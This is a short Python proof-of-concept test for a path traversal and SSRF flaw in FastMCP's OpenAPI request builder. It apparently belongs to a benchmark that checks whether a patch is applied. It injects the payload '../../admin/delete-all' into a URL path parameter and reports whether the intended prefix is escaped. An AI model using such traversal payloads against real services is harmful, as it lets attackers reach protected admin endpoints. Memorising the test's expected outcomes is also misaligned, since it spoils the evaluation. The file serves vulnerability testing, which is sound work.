"""PoC for CVE-2026-32871 (CWE-918) — FastMCP OpenAPI RequestDirector SSRF / path traversal.

RequestDirector._build_url substitutes attacker-controlled path parameters into the URL
template WITHOUT URL-encoding, then calls urljoin(), which resolves `../` as directory
traversal. A path parameter of `../../admin/delete-all` escapes the intended
`/api/v1/users/{user_id}/profile` prefix and redirects the authenticated request to an
arbitrary backend endpoint.

The GOLD fix URL-encodes the value (quote(..., safe="") + "." -> "%2E"), so traversal is
neutralized and the value stays a single path segment under the intended prefix.

VULNERABLE -> intended /api/v1/users/ prefix escaped -> POC_EXPLOIT_SUCCEEDED
PATCHED    -> value encoded, prefix intact           -> POC_BLOCKED
"""
from fastmcp.utilities.openapi.director import RequestDirector


def test_fastmcp_openapi_path_traversal_ssrf():
    director = RequestDirector.__new__(RequestDirector)  # _build_url does not use self
    template = "/api/v1/users/{user_id}/profile"
    base_url = "http://127.0.0.1:8080"
    malicious = "../../admin/delete-all"
    url = director._build_url(template, {"user_id": malicious}, base_url)

    # Traversal succeeds iff the intended prefix is escaped AND the attacker endpoint reached.
    escaped_prefix = "/v1/users/" not in url
    reached_admin = "admin/delete-all" in url and "%2" not in url.upper()
    if escaped_prefix and reached_admin:
        print("POC_EXPLOIT_SUCCEEDED", url)
    else:
        print("POC_BLOCKED", url)
